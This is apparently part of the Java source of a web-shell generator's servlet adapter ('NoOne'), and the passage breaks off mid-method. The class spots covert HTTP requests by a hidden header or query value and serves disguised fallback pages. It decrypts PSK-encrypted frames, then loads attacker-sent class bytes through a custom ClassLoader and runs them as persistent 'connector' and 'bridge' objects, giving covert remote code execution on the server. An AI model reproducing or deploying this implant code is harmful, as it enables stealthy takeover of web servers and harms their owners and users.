package com.noone.javagen.adapter;

import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import javax.servlet.http.HttpServletRequest;
import javax.servlet.http.HttpServletResponse;
import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.net.URLDecoder;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.Locale;
import java.util.zip.GZIPInputStream;

public abstract class NoOneAdapterBase extends ClassLoader {

    protected static final int NN_MIN_FRAME_SIZE = 64;
    protected static final int NN_MAX_FRAME_SIZE = 1048640;
    private static final int NN_MIN_DUPLEX_SIZE = 24;

    protected volatile Object connector;
    private static volatile Object sharedConnector;
    private static volatile byte[] sharedConnectorDigest;
    private static volatile Object streamBridge;

    protected static String cfgTrafficName;
    protected static String cfgTrafficValue;
    protected static String cfgRequestMethod;
    protected static String cfgRequestContentType;
    protected static String cfgRequestFieldName;
    protected static String cfgReqLeftAnchor;
    protected static String cfgReqRightAnchor;
    protected static int cfgMaxEncodedBodyBytes;
    protected static int cfgRespStatus;
    protected static String cfgRespContentType;
    protected static String[] cfgRespHeaders;
    protected static boolean cfgRespHasCacheControl;
    protected static String cfgRespCarrierField;
    protected static String cfgRespTemplatePrefix;
    protected static String cfgRespTemplateSuffix;
    protected static int cfgFallbackStatus;
    protected static String cfgFallbackContentType;
    protected static String cfgFallbackBody;

    private static final Object[] TRANSFERS = new Object[4];
    private static Object[] frameTransfers;
    private static Object[] respTransfers;
    private static final byte[][] REPLAY_NONCES = new byte[256][];
    private static final byte[] BOOT_ID = new byte[8];
    private static volatile byte[][] cachedKeys;
    private static int replayCursor;
    private static int responseCounter;

    static {
        new SecureRandom().nextBytes(BOOT_ID);
    }

    protected String cfgTrafficMode() {
        return "header";
    }

    protected String[] cfgReqMatchRules() {
        return new String[0];
    }

    protected String cfgRespEncoding() {
        return "raw";
    }

    protected NoOneAdapterBase() {
        super(resolveParentLoader());
    }

    protected static ClassLoader resolveParentLoader() {
        ClassLoader cl = NoOneAdapterBase.class.getClassLoader();
        return cl != null ? cl : Thread.currentThread().getContextClassLoader();
    }

    protected Class defineBootstrapClass(String className, byte[] bytes) {
        try {
            java.lang.reflect.Constructor ctor = getClass().getDeclaredConstructor(new Class[0]);
            ctor.setAccessible(true);
            return ((NoOneAdapterBase) ctor.newInstance(new Object[0])).defineClass(className, bytes, 0, bytes.length);
        } catch (Throwable error) {
            throw new IllegalStateException(error);
        }
    }

    protected boolean bootstrapConnectorCommand(Object value) {
        if (!(value instanceof Object[])) return false;
        Object[] cmd = (Object[]) value;
        if ((cmd.length == 2 || cmd.length == 3) && "bootstrap_connector".equals(cmd[0]) && cmd[1] != null) {
            byte[] nextDigest = cmd.length == 3 && cmd[2] instanceof byte[] ? (byte[]) cmd[2] : null;
            Object oldConn = null;
            Object oldBridge = null;
            synchronized (getClass()) {
                if (sharedConnector != null && (nextDigest == null || Arrays.equals(sharedConnectorDigest, nextDigest))) {
                    connector = sharedConnector;
                    return true;
                }
                oldConn = sharedConnector;
                oldBridge = streamBridge;
                sharedConnector = cmd[1];
                sharedConnectorDigest = nextDigest;
                streamBridge = null;
                connector = sharedConnector;
                if (oldConn != null) {
                    new SecureRandom().nextBytes(BOOT_ID);
                }
            }
            if (oldBridge != null) {
                try { oldBridge.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
            }
            if (oldConn != null) {
                try { oldConn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
            }
            return true;
        }
        return false;
    }

    protected void shutdownAdapter() {
        Object oldConn;
        Object oldBridge;
        synchronized (getClass()) {
            oldConn = sharedConnector != null ? sharedConnector : connector;
            oldBridge = streamBridge;
            sharedConnector = null;
            sharedConnectorDigest = null;
            streamBridge = null;
            connector = null;
        }
        if (oldBridge != null) {
            try { oldBridge.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
        if (oldConn != null) {
            try { oldConn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
    }

    protected boolean bridgeCommand(Object value) {
        if (bootstrapConnectorCommand(value)) return true;
        if (!(value instanceof Object[])) return false;
        Object[] cmd = (Object[]) value;
        Object next = null;
        if (cmd.length == 4 && "install_bridge".equals(cmd[0])
                && cmd[1] instanceof String && cmd[2] instanceof byte[] && cmd[3] != null) {
            try {
                next = defineBootstrapClass((String) cmd[1], (byte[]) cmd[2])
                        .getConstructor(new Class[0]).newInstance(new Object[0]);
                if (!next.equals(new Object[]{"init", cmd[3]})) return false;
            } catch (Throwable error) {
                return false;
            }
        } else if (cmd.length != 1 || !"uninstall_bridge".equals(cmd[0])) {
            return false;
        }
        Object prev;
        synchronized (getClass()) {
            prev = streamBridge;
            streamBridge = next;
        }
        if (prev != null) {
            try { prev.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
        }
        return true;
    }

    @Override
    public boolean equals(Object value) {
        return bridgeCommand(value) || super.equals(value);
    }

    protected static String cfgPskHex() {
        return "__NN_PSK_HEX__";
    }

    protected static String cfgSiteBaseIdHex() {
        return "";
    }

    protected static int cfgRuntimeFlags() {
        return 0;
    }

    private static Object[] duplexFormat() {
        return null;
    }

    protected static byte[] handleBootstrapFrameChunked(byte[] wire, Object hostHook,
                                                        String pskHex, String siteBaseIdHex, int runtimeFlags) {
        if (wire == null || wire.length < 64 || ((wire[2] >>> 4) & 15) != 4
                || (wire[2] & 15) > 8 || (wire[3] & 1) != 0) return null;
        int suite = wire[4] & 255;
        if (suite != 1 && suite != 2) return null;
        byte[] psk = decodeHex(pskHex, 32);
        if (psk == null) return null;
        byte[] siteBaseId;
        if (siteBaseIdHex == null || siteBaseIdHex.length() == 0) {
            try {
                MessageDigest md = MessageDigest.getInstance("SHA-256");
                md.update(utf8Bytes("NNEP2-EP"));
                siteBaseId = Arrays.copyOf(md.digest(psk), 12);
            } catch (Exception error) {
                throw new IllegalStateException(error);
            }
        } else {
            siteBaseId = decodeHex(siteBaseIdHex, 12);
            if (siteBaseId == null) return null;
        }
        byte[][] keys = keys(psk, siteBaseId);
        if (wire[0] != keys[0][0] || wire[1] != keys[0][1]) return null;
        for (int i = 0; i < 12; i++) {
            if (wire[i + 8] != siteBaseId[i]) return null;
        }
        int payloadLen = ((wire[5] & 255) << 16) | ((wire[6] & 255) << 8) | (wire[7] & 255);
        if (payloadLen < 0 || payloadLen > 1048576 || payloadLen != wire.length - 64) return null;
        if (Math.abs(System.currentTimeMillis() / 1000L - (beInt(wire, 24) & 0xffffffffL)) > 120L) {
            return null;
        }
        byte[] nonce = Arrays.copyOfRange(wire, 24, 36);
        byte[] plain = openFrame(suite, keys, wire, nonce, payloadLen);
        if (plain == null) return null;
        synchronized (REPLAY_NONCES) {
            for (int i = 0; i < 256; i++) {
                if (Arrays.equals(nonce, REPLAY_NONCES[i])) return null;
            }
            REPLAY_NONCES[replayCursor] = nonce;
            replayCursor = (replayCursor + 1) & 255;
        }
        int flags = wire[3] & 255;
        if ((flags & 0x20) == 0) {
            byte[] ch = nnbs(24, 1);
            ch[6] = 5;
            putBeInt(ch, 8, runtimeFlags);
            putBeInt(ch, 12, 262144);
            System.arraycopy(BOOT_ID, 0, ch, 16, 8);
            return response(wire, nonce, keys, 0x30, ch);
        }
        if ((flags & 0x21) != 0x20 || (wire[2] & 15) != 0
                || plain.length < 6 || beInt(plain, 0) != 0x4e4e4253 || plain[4] != 4) {
            return null;
        }
        int op = plain[5] & 255;
        if (op == 4) {
            if (sharedConnector == null) {
                byte[] ch = nnbs(24, 1);
                ch[6] = 5;
                putBeInt(ch, 8, runtimeFlags);
                putBeInt(ch, 12, 262144);
                System.arraycopy(BOOT_ID, 0, ch, 16, 8);
                return response(wire, nonce, keys, 0x30, ch);
            }
            return pullStashedResponse(wire, nonce, keys, plain);
        }
        if (plain.length < 56) return bootstrapError(wire, nonce, keys, "chunk_invalid");
        if (op == 3) {
            if (sharedConnector == null) {
                byte[] ch = nnbs(24, 1);
                ch[6] = 5;
                putBeInt(ch, 8, runtimeFlags);
                putBeInt(ch, 12, 262144);
                System.arraycopy(BOOT_ID, 0, ch, 16, 8);
                return response(wire, nonce, keys, 0x30, ch);
            }
            return handleChunkedFrame(wire, nonce, keys, plain);
        }
        if (plain.length < 60 || (op != 1 && op != 2)) return bootstrapError(wire, nonce, keys, "chunk_invalid");
        int comp = plain[6] & 255;
        int metaLen = plain[7] & 255;
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        int payloadOff = 56 + metaLen;
        String metadata = "";
        if (comp <= 1 && totalChunks >= 1 && totalChunks <= 64
                && totalPayloadLen >= 0 && totalPayloadLen <= 262144 && payloadOff <= plain.length) {
            try { metadata = new String(plain, 56, metaLen, "UTF-8"); } catch (Exception ignored) { }
        }
        if (metadata.length() == 0 || metadata.length() > 255
                || metadata.indexOf('/') >= 0 || metadata.indexOf('[') >= 0 || metadata.indexOf(';') >= 0) {
            return bootstrapError(wire, nonce, keys, "chunk_invalid");
        }
        byte[] digest = Arrays.copyOfRange(plain, 24, 56);
        byte[] payload = Arrays.copyOfRange(plain, payloadOff, plain.length);
        byte[] stageBytes;
        byte[] innerWire = null;
        if (op == 2) {
            if (chunkIndex != 0 || totalChunks != 1 || payload.length < 4) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            int connLen = beInt(payload, 0);
            if (connLen != totalPayloadLen || connLen < 0 || connLen > payload.length - 4) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            stageBytes = Arrays.copyOfRange(payload, 4, connLen + 4);
            innerWire = Arrays.copyOfRange(payload, connLen + 4, payload.length);
        } else {
            if (chunkIndex >= totalChunks || payload.length > 262144) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            Object staged = stageChunk(plain, digest, metadata, payload);
            if (staged instanceof String) return bootstrapError(wire, nonce, keys, (String) staged);
            if (staged instanceof Integer) {
                int nextIndex = ((Integer) staged).intValue();
                if (nextIndex < 0) return response(wire, nonce, keys, 0x20, nnbs(8, 1));
                byte[] ack = nnbs(8, 0);
                ack[6] = (byte) (nextIndex >>> 8);
                ack[7] = (byte) nextIndex;
                return response(wire, nonce, keys, 0x20, ack);
            }
            stageBytes = (byte[]) staged;
        }
        try {
            byte[] rawBytes = comp == 0 ? stageBytes : decompress(stageBytes);
            if (!MessageDigest.isEqual(digest, MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(wire, nonce, keys, "digest_mismatch");
            }
            Class type = ((NoOneAdapterBase) hostHook).defineBootstrapClass(metadata, rawBytes);
            Object conn = type.getConstructor(new Class[]{byte[].class, byte[].class, Integer.TYPE, Object.class})
                    .newInstance(new Object[]{psk, siteBaseId, Integer.valueOf(runtimeFlags), op == 2 ? null : hostHook});
            if (op == 2) {
                try {
                    byte[][] holder = new byte[1][];
                    if (!conn.equals(new Object[]{"frame", innerWire, holder,
                            Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                        return bootstrapError(wire, nonce, keys, "load_failed");
                    }
                    return holder[0];
                } finally {
                    try { conn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
                }
            }
            if (!hostHook.equals(new Object[]{"bootstrap_connector", conn, digest})) {
                return bootstrapError(wire, nonce, keys, "load_failed");
            }
            return response(wire, nonce, keys, 0x20, nnbs(8, 1));
        } catch (Throwable error) {
            return bootstrapError(wire, nonce, keys, "load_failed");
        }
    }

    protected static byte[] handleBootstrapFrame(byte[] wire, Object hostHook,
                                                 String pskHex, String siteBaseIdHex, int runtimeFlags) {
        if (wire == null || wire.length < 64 || ((wire[2] >>> 4) & 15) != 4
                || (wire[2] & 15) > 8 || (wire[3] & 1) != 0) return null;
        int suite = wire[4] & 255;
        if (suite != 1 && suite != 2) return null;
        byte[] psk = decodeHex(pskHex, 32);
        if (psk == null) return null;
        byte[] siteBaseId;
        if (siteBaseIdHex == null || siteBaseIdHex.length() == 0) {
            try {
                MessageDigest md = MessageDigest.getInstance("SHA-256");
                md.update(utf8Bytes("NNEP2-EP"));
                siteBaseId = Arrays.copyOf(md.digest(psk), 12);
            } catch (Exception error) {
                throw new IllegalStateException(error);
            }
        } else {
            siteBaseId = decodeHex(siteBaseIdHex, 12);
            if (siteBaseId == null) return null;
        }
        byte[][] keys = keys(psk, siteBaseId);
        if (wire[0] != keys[0][0] || wire[1] != keys[0][1]) return null;
        for (int i = 0; i < 12; i++) {
            if (wire[i + 8] != siteBaseId[i]) return null;
        }
        int payloadLen = ((wire[5] & 255) << 16) | ((wire[6] & 255) << 8) | (wire[7] & 255);
        if (payloadLen < 0 || payloadLen > 1048576 || payloadLen != wire.length - 64) return null;
        if (Math.abs(System.currentTimeMillis() / 1000L - (beInt(wire, 24) & 0xffffffffL)) > 120L) {
            return null;
        }
        byte[] nonce = Arrays.copyOfRange(wire, 24, 36);
        byte[] plain = openFrame(suite, keys, wire, nonce, payloadLen);
        if (plain == null) return null;
        synchronized (REPLAY_NONCES) {
            for (int i = 0; i < 256; i++) {
                if (Arrays.equals(nonce, REPLAY_NONCES[i])) return null;
            }
            REPLAY_NONCES[replayCursor] = nonce;
            replayCursor = (replayCursor + 1) & 255;
        }
        int flags = wire[3] & 255;
        if ((flags & 0x20) == 0) {
            byte[] ch = nnbs(24, 1);
            ch[6] = 5;
            putBeInt(ch, 8, runtimeFlags);
            putBeInt(ch, 12, 262144);
            System.arraycopy(BOOT_ID, 0, ch, 16, 8);
            return response(wire, nonce, keys, 0x30, ch);
        }
        if ((flags & 0x21) != 0x20 || (wire[2] & 15) != 0
                || plain.length < 60 || beInt(plain, 0) != 0x4e4e4253 || plain[4] != 4) {
            return null;
        }
        int op = plain[5] & 255;
        if (op != 1 && op != 2) return bootstrapError(wire, nonce, keys, "chunk_invalid");
        int comp = plain[6] & 255;
        int metaLen = plain[7] & 255;
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        int payloadOff = 56 + metaLen;
        String metadata = "";
        if (comp <= 1 && totalChunks >= 1 && totalChunks <= 64
                && totalPayloadLen >= 0 && totalPayloadLen <= 262144 && payloadOff <= plain.length) {
            try { metadata = new String(plain, 56, metaLen, "UTF-8"); } catch (Exception ignored) { }
        }
        if (metadata.length() == 0 || metadata.length() > 255
                || metadata.indexOf('/') >= 0 || metadata.indexOf('[') >= 0 || metadata.indexOf(';') >= 0) {
            return bootstrapError(wire, nonce, keys, "chunk_invalid");
        }
        byte[] digest = Arrays.copyOfRange(plain, 24, 56);
        byte[] payload = Arrays.copyOfRange(plain, payloadOff, plain.length);
        byte[] stageBytes;
        byte[] innerWire = null;
        if (op == 2) {
            if (chunkIndex != 0 || totalChunks != 1 || payload.length < 4) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            int connLen = beInt(payload, 0);
            if (connLen != totalPayloadLen || connLen < 0 || connLen > payload.length - 4) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            stageBytes = Arrays.copyOfRange(payload, 4, connLen + 4);
            innerWire = Arrays.copyOfRange(payload, connLen + 4, payload.length);
        } else {
            if (chunkIndex >= totalChunks || payload.length > 262144) {
                return bootstrapError(wire, nonce, keys, "chunk_invalid");
            }
            Object staged = stageChunk(plain, digest, metadata, payload);
            if (staged instanceof String) return bootstrapError(wire, nonce, keys, (String) staged);
            if (staged instanceof Integer) {
                int nextIndex = ((Integer) staged).intValue();
                if (nextIndex < 0) return response(wire, nonce, keys, 0x20, nnbs(8, 1));
                byte[] ack = nnbs(8, 0);
                ack[6] = (byte) (nextIndex >>> 8);
                ack[7] = (byte) nextIndex;
                return response(wire, nonce, keys, 0x20, ack);
            }
            stageBytes = (byte[]) staged;
        }
        try {
            byte[] rawBytes = comp == 0 ? stageBytes : decompress(stageBytes);
            if (!MessageDigest.isEqual(digest, MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(wire, nonce, keys, "digest_mismatch");
            }
            Class type = ((NoOneAdapterBase) hostHook).defineBootstrapClass(metadata, rawBytes);
            Object conn = type.getConstructor(new Class[]{byte[].class, byte[].class, Integer.TYPE, Object.class})
                    .newInstance(new Object[]{psk, siteBaseId, Integer.valueOf(runtimeFlags), op == 2 ? null : hostHook});
            if (op == 2) {
                try {
                    byte[][] holder = new byte[1][];
                    if (!conn.equals(new Object[]{"frame", innerWire, holder,
                            Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                        return bootstrapError(wire, nonce, keys, "load_failed");
                    }
                    return holder[0];
                } finally {
                    try { conn.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
                }
            }
            if (!hostHook.equals(new Object[]{"bootstrap_connector", conn, digest})) {
                return bootstrapError(wire, nonce, keys, "load_failed");
            }
            return response(wire, nonce, keys, 0x20, nnbs(8, 1));
        } catch (Throwable error) {
            return bootstrapError(wire, nonce, keys, "load_failed");
        }
    }

    private static Object stageChunk(byte[] plain, byte[] digest, String metadata, byte[] payload) {
        int chunkMeta = beInt(plain, 16);
        int chunkIndex = chunkMeta >>> 16;
        int totalChunks = chunkMeta & 65535;
        int totalPayloadLen = beInt(plain, 20);
        int comp = plain[6] & 255;
        byte[] transferId = Arrays.copyOfRange(plain, 8, 16);
        synchronized (TRANSFERS) {
            if (sharedConnector != null && Arrays.equals(sharedConnectorDigest, digest)) return Integer.valueOf(-1);
            long now = System.currentTimeMillis();
            int slot = -1;
            int freeSlot = -1;
            for (int i = 0; i < 4; i++) {
                Object[] t = (Object[]) TRANSFERS[i];
                if (t != null && now - ((Long) t[5]).longValue() > 60000L) {
                    TRANSFERS[i] = null;
                    t = null;
                }
                if (t == null) {
                    if (freeSlot < 0) freeSlot = i;
                } else if (slot < 0 && Arrays.equals((byte[]) t[0], transferId)) {
                    int[] meta = (int[]) t[2];
                    if (Arrays.equals((byte[]) t[1], digest) && meta[0] == totalChunks
                            && meta[1] == totalPayloadLen && meta[2] == comp && t[3].equals(metadata)) {
                        slot = i;
                    } else {
                        TRANSFERS[i] = null;
                        if (freeSlot < 0) freeSlot = i;
                    }
                }
            }
            if (slot < 0) {
                if (freeSlot < 0) return "transfer_limit";
                slot = freeSlot;
                TRANSFERS[slot] = new Object[]{transferId, digest,
                        new int[]{totalChunks, totalPayloadLen, comp}, metadata, new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] transfer = (Object[]) TRANSFERS[slot];
            transfer[5] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) transfer[4];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], payload)) {
                TRANSFERS[slot] = null;
                return "chunk_invalid";
            }
            chunks[chunkIndex] = payload;
            int total = 0;
            for (int i = 0; i < totalChunks; i++) {
                if (chunks[i] == null) return Integer.valueOf(i);
                total += chunks[i].length;
            }
            TRANSFERS[slot] = null;
            if (total != totalPayloadLen) return "chunk_invalid";
            byte[] stageBytes = new byte[totalPayloadLen];
            for (int i = 0, off = 0; i < totalChunks; i++) {
                System.arraycopy(chunks[i], 0, stageBytes, off, chunks[i].length);
                off += chunks[i].length;
            }
            return stageBytes;
        }
    }

    private static byte[] decompress(byte[] data) throws IOException {
        GZIPInputStream in = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            ByteArrayOutputStream out = new ByteArrayOutputStream(Math.min(data.length * 2, 262144));
            byte[] buf = new byte[4096];
            int n;
            while ((n = in.read(buf)) >= 0) {
                if (out.size() + n > 262144) throw new IOException();
                out.write(buf, 0, n);
            }
            return out.toByteArray();
        } finally {
            in.close();
        }
    }

    private static byte[][] keys(byte[] psk, byte[] siteBaseId) {
        byte[][] cur = cachedKeys;
        if (cur != null && Arrays.equals(psk, cur[5]) && Arrays.equals(siteBaseId, cur[6])) return cur;
        byte[] prk = hmac(siteBaseId, psk, psk.length);
        byte[][] res = new byte[][]{
                hmac(prk, utf8Bytes("nnep4/magic\1"), 12),
                hmac(prk, utf8Bytes("nnep4/c2e/enc\1"), 14),
                hmac(prk, utf8Bytes("nnep4/c2e/mac\1"), 14),
                hmac(prk, utf8Bytes("nnep4/e2c/enc\1"), 14),
                hmac(prk, utf8Bytes("nnep4/e2c/mac\1"), 14),
                psk, siteBaseId};
        cachedKeys = res;
        return res;
    }

    private static byte[] nnbs(int size, int b5) {
        byte[] b = new byte[size];
        putBeInt(b, 0, 0x4e4e4253);
        b[4] = 4;
        b[5] = (byte) b5;
        return b;
    }

    private static byte[] bootstrapError(byte[] req, byte[] reqNonce, byte[][] keys, String code) {
        byte[] msg = utf8Bytes(code);
        byte[] plain = nnbs(6 + msg.length, 255);
        System.arraycopy(msg, 0, plain, 6, msg.length);
        return response(req, reqNonce, keys, 0x30, plain);
    }

    private static byte[] response(byte[] req, byte[] reqNonce, byte[][] keys, int flags, byte[] plain) {
        int suite = req[4] & 255;
        byte[] out = new byte[64 + plain.length];
        out[0] = keys[0][0];
        out[1] = keys[0][1];
        out[2] = (byte) (0x40 | (req[2] & 15));
        out[3] = (byte) (1 | flags);
        out[4] = (byte) suite;
        out[5] = (byte) (plain.length >>> 16);
        out[6] = (byte) (plain.length >>> 8);
        out[7] = (byte) plain.length;
        System.arraycopy(keys[6], 0, out, 8, 12);
        System.arraycopy(req, 20, out, 20, 4);
        System.arraycopy(req, 36, out, 36, 12);
        long now = System.currentTimeMillis();
        putBeInt(out, 24, (int) (now / 1000L));
        int ctr;
        synchronized (REPLAY_NONCES) {
            ctr = ++responseCounter;
        }
        byte[] ts = utf8Bytes(Long.toString(now));
        byte[] mat = Arrays.copyOf(reqNonce, reqNonce.length + ts.length + 4);
        System.arraycopy(ts, 0, mat, reqNonce.length, ts.length);
        putBeInt(mat, mat.length - 4, ctr);
        System.arraycopy(hmac(keys[4], mat, mat.length), 0, out, 28, 8);
        sealFrame(suite, keys, out, Arrays.copyOfRange(out, 24, 36), plain);
        return out;
    }

    private static byte[] openFrame(int suite, byte[][] keys, byte[] wire, byte[] nonce, int payloadLen) {
        try {
            SecretKeySpec aesKey = new SecretKeySpec(Arrays.copyOf(keys[1], 16), "AES");
            if (suite == 1) {
                Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
                Object spec = Class.forName("javax.crypto.spec.GCMParameterSpec")
                        .getConstructor(new Class[]{Integer.TYPE, byte[].class})
                        .newInstance(new Object[]{Integer.valueOf(128), nonce});
                cipher.init(Cipher.DECRYPT_MODE, aesKey, (java.security.spec.AlgorithmParameterSpec) spec);
                cipher.getClass().getMethod("updateAAD", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE})
                        .invoke(cipher, new Object[]{wire, Integer.valueOf(0), Integer.valueOf(48)});
                return cipher.doFinal(wire, 48, payloadLen + 16);
            }
            if (!MessageDigest.isEqual(Arrays.copyOf(hmac(keys[2], wire, wire.length - 16), 16),
                    Arrays.copyOfRange(wire, wire.length - 16, wire.length))) return null;
            byte[] iv = new byte[16];
            System.arraycopy(nonce, 0, iv, 0, 12);
            iv[15] = 1;
            Cipher cipher = Cipher.getInstance("AES/CTR/NoPadding");
            cipher.init(Cipher.DECRYPT_MODE, aesKey, new IvParameterSpec(iv));
            return cipher.doFinal(wire, 48, payloadLen);
        } catch (Throwable error) {
            return null;
        }
    }

    private static void sealFrame(int suite, byte[][] keys, byte[] out, byte[] nonce, byte[] plain) {
        try {
            SecretKeySpec aesKey = new SecretKeySpec(Arrays.copyOf(keys[3], 16), "AES");
            if (suite == 1) {
                Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
                Object spec = Class.forName("javax.crypto.spec.GCMParameterSpec")
                        .getConstructor(new Class[]{Integer.TYPE, byte[].class})
                        .newInstance(new Object[]{Integer.valueOf(128), nonce});
                cipher.init(Cipher.ENCRYPT_MODE, aesKey, (java.security.spec.AlgorithmParameterSpec) spec);
                cipher.getClass().getMethod("updateAAD", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE})
                        .invoke(cipher, new Object[]{out, Integer.valueOf(0), Integer.valueOf(48)});
                byte[] ctAndTag = cipher.doFinal(plain, 0, plain.length);
                System.arraycopy(ctAndTag, 0, out, 48, ctAndTag.length);
                return;
            }
            byte[] iv = new byte[16];
            System.arraycopy(nonce, 0, iv, 0, 12);
            iv[15] = 1;
            Cipher cipher = Cipher.getInstance("AES/CTR/NoPadding");
            cipher.init(Cipher.ENCRYPT_MODE, aesKey, new IvParameterSpec(iv));
            byte[] enc = cipher.doFinal(plain, 0, plain.length);
            System.arraycopy(enc, 0, out, 48, enc.length);
            System.arraycopy(hmac(keys[4], out, out.length - 16), 0, out, out.length - 16, 16);
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    protected static byte[] decodeHex(String value, int length) {
        if (value == null) return null;
        int n = value.length();
        if (length >= 0 ? n != length * 2 : (n & 1) != 0) return null;
        byte[] out = new byte[n >>> 1];
        for (int i = 0; i < out.length; i++) {
            int hi = Character.digit(value.charAt(i * 2), 16);
            int lo = Character.digit(value.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) return null;
            out[i] = (byte) ((hi << 4) | lo);
        }
        return out;
    }

    private static byte[] hmac(byte[] key, byte[] value, int length) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            mac.update(value, 0, length);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static int beInt(byte[] b, int o) {
        return ((b[o] & 255) << 24) | ((b[o + 1] & 255) << 16)
                | ((b[o + 2] & 255) << 8) | (b[o + 3] & 255);
    }

    private static void putBeInt(byte[] b, int o, int v) {
        b[o] = (byte) (v >>> 24);
        b[o + 1] = (byte) (v >>> 16);
        b[o + 2] = (byte) (v >>> 8);
        b[o + 3] = (byte) v;
    }

    protected static byte[] decodeBase64(String value) {
        return decodeB64(value, false);
    }

    protected static byte[] decodeBase64Url(String value) {
        return decodeB64(value, true);
    }

    private static byte[] decodeB64(String value, boolean strictUrl) {
        if (value == null || value.length() == 0) return new byte[0];
        int len = value.length();
        if (strictUrl) {
            int pad = value.indexOf('=');
            if (pad >= 0) {
                if (len - pad > 2 || (len & 3) != 0) return null;
                for (int i = pad; i < len; i++) {
                    if (value.charAt(i) != '=') return null;
                }
            } else if ((len & 3) == 1) {
                return null;
            }
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream((len * 3) / 4);
        int buf = 0;
        int bits = 0;
        for (int i = 0; i < len; i++) {
            char c = value.charAt(i);
            if (c == '=') break;
            int d = c >= 'A' && c <= 'Z' ? c - 'A'
                    : c >= 'a' && c <= 'z' ? c - 'a' + 26
                    : c >= '0' && c <= '9' ? c - '0' + 52
                    : (c == '+' || c == '-') ? 62
                    : (c == '/' || c == '_') ? 63 : -1;
            if (d < 0 || (strictUrl && (c == '+' || c == '/'))) {
                if (strictUrl) return null;
                continue;
            }
            buf = (buf << 6) | d;
            bits += 6;
            if (bits >= 8) {
                bits -= 8;
                out.write((buf >>> bits) & 255);
            }
        }
        return out.toByteArray();
    }

    protected static String encodeBase64Url(byte[] value) {
        return encodeB64(value, true);
    }

    private static String encodeB64(byte[] value, boolean url) {
        if (value == null || value.length == 0) return "";
        String alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789" + (url ? "-_" : "+/");
        StringBuilder out = new StringBuilder((value.length * 4 + 2) / 3);
        int i = 0;
        while (i + 2 < value.length) {
            int a = value[i++] & 255;
            int b = value[i++] & 255;
            int c = value[i++] & 255;
            out.append(alpha.charAt(a >>> 2))
                    .append(alpha.charAt(((a & 3) << 4) | (b >>> 4)))
                    .append(alpha.charAt(((b & 15) << 2) | (c >>> 6)))
                    .append(alpha.charAt(c & 63));
        }
        int rem = value.length - i;
        if (rem == 1) {
            int a = value[i] & 255;
            out.append(alpha.charAt(a >>> 2)).append(alpha.charAt((a & 3) << 4));
            if (!url) out.append("==");
        } else if (rem == 2) {
            int a = value[i++] & 255;
            int b = value[i] & 255;
            out.append(alpha.charAt(a >>> 2))
                    .append(alpha.charAt(((a & 3) << 4) | (b >>> 4)))
                    .append(alpha.charAt((b & 15) << 2));
            if (!url) out.append('=');
        }
        return out.toString();
    }

    protected boolean matchesTraffic(HttpServletRequest req) {
        return matchesRequestShape(req);
    }

    protected boolean matchesTrafficHeader(HttpServletRequest req) {
        if (!matchesRequestShape(req)) return false;
        String name = cfgTrafficName;
        String expected = cfgTrafficValue;
        if (name == null || name.length() == 0) return false;
        Enumeration values = req.getHeaders(name);
        if (values != null) {
            boolean found = false;
            while (values.hasMoreElements()) {
                Object raw = values.nextElement();
                if (raw == null) continue;
                found = true;
                if (expected == null || expected.length() == 0 || raw.toString().indexOf(expected) >= 0) return true;
            }
            if (found) return false;
        }
        String actual = req.getHeader(name);
        return actual != null && (expected == null || expected.length() == 0 || actual.indexOf(expected) >= 0);
    }

    protected boolean matchesTrafficQuery(HttpServletRequest req) {
        String name = cfgTrafficName;
        return matchesRequestShape(req) && name != null && name.length() > 0
                && matchQuery(req.getQueryString(), name, "exact", cfgTrafficValue);
    }

    protected boolean matchesTrafficReject(HttpServletRequest req) {
        return false;
    }

    protected boolean matchesRequestShape(HttpServletRequest req) {
        return true;
    }

    protected boolean matchesRequestShapeMethod(HttpServletRequest req) {
        return streamRequest(req) || cfgRequestMethod.equalsIgnoreCase(req.getMethod());
    }

    protected boolean matchesRequestShapeContent(HttpServletRequest req) {
        if (streamRequest(req)) return true;
